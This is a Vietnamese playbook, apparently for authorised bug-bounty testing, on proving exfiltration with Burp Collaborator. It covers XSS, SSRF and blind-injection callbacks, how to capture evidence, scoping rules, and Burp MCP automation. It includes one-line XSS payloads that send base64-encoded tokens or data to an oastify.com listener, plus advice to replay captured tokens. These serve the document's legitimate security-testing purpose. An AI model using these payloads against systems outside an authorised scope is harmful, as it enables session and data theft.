# OAST / exfil bằng Burp Collaborator

Dùng khi cần chứng minh dữ liệu/request đi ra một domain bên ngoài: XSS đọc token/PII rồi exfil, SSRF, blind XSS, blind RCE, email injection... Bằng chứng là một interaction thật trên listener do người kiểm thử kiểm soát.

## Quy trình Burp Collaborator (Burp Pro)

1. **Tạo listener unique:** mở tab **Collaborator** trong Burp → *Copy to clipboard* (hoặc *Generate Collaborator payload*) để lấy subdomain unique cho từng test, dạng `<id>.oastify.com` (hoặc `burpcollaborator.net`). Mỗi bước/biến thể dùng một subdomain riêng để biết callback thuộc bước nào.
2. **Gửi payload exfil:**
   - XSS: `new Image().src='https://<id>.oastify.com/?d='+encodeURIComponent(btoa(data))` — GET, không cần CORS. Có thể dùng `fetch('https://<id>.oastify.com/?d='+..., {mode:'no-cors'})` nếu CSP `connect-src` cho phép; luôn kiểm tra CSP `img-src` / `connect-src` trước (xem header hoặc ảnh Burp).
   - SSRF / blind XSS: đặt URL `https://<id>.oastify.com/` vào param, header hoặc body.
   - Token/JWT dài: base64url rồi gửi qua query; nếu CSP chặn ảnh thì thử `fetch`/`location`/form, hoặc DNS label (subdomain) khi HTTP bị chặn.
3. **Nhận callback:** bấm **Poll now** trong Collaborator client; mở interaction HTTP/DNS → xem timestamp, subdomain, path/query/headers.
4. **Lưu bằng chứng:** chụp ảnh tab Collaborator đang mở interaction (thấy timestamp + subdomain + path/query chứa dữ liệu) → `screenshots/buoc-<N>-oast-collaborator.png`; lưu raw interaction (copy) vào `evidence/oast_<name>.txt`; manifest ghi `kind: "oast"`.
5. **Chứng minh impact:** sau callback, replay token/credential lấy được qua Burp Repeater/curl để chứng minh giá trị còn sống (đọc PII/ATO nếu self-owned), không dừng ở callback.

## Dữ liệu & phạm vi

- **Tài khoản test của mình (self-owned/throwaway):** exfil thoải mái để chứng minh; vẫn nên dùng throwaway và revoke/rotate token sau khi kiểm thử; token của tài khoản test không cần che `***` trong ảnh.
- **Tài khoản/dữ liệu người dùng khác:** chỉ chứng minh tối thiểu — 1 trường không nhạy cảm, marker hoặc prefix; không kéo full PII/records ra ngoài; ưu tiên chứng minh truy cập bằng replay/read thay vì exfil hàng loạt.
- **Chính sách chương trình:** kiểm tra program có cấm OAST/domain ngoài không. Nếu cấm hoặc Collaborator bị chặn → fallback `interactsh` (CLI, self-host được), webhook.site, hoặc listener self-hosted; ghi rõ provider trong report.

## Automation

- **Burp MCP (`mcp__burp__*`) — khi Burp MCP bật**: `generate_collaborator_payload(customData)` (customData ≤16 ký tự alphanumeric) → payload + payloadId + server; `get_collaborator_interactions(payloadId)` → interaction text (type/timestamp/client IP/data) — poll/verify OAST bằng text **trước** khi chụp UI (khỏi bấm Poll now thủ công). Ảnh evidence vẫn phải chụp tab Collaborator (interaction đã mở) như mục 4.
- IAB không route qua Burp vẫn gửi callback tới Collaborator bình thường; interaction có thể đến sau vài giây — chờ hoặc poll lại (MCP hoặc Poll now trong Burp).
- `burp_ui.ps1` chưa có action Collaborator (toạ độ tab chưa calibrate trên máy 1936x1048): sau khi interaction đã hiện (MCP poll hoặc Poll now), mở interaction rồi chạy `-Action shot -Out "<file>"` hoặc dùng CUA; hoặc thêm helper `-Action collaborator` sau.
- Polling headless: dùng `interactsh-client` làm fallback (in interaction tương đương), nhưng ưu tiên ảnh Collaborator cho report nếu chương trình chấp nhận.
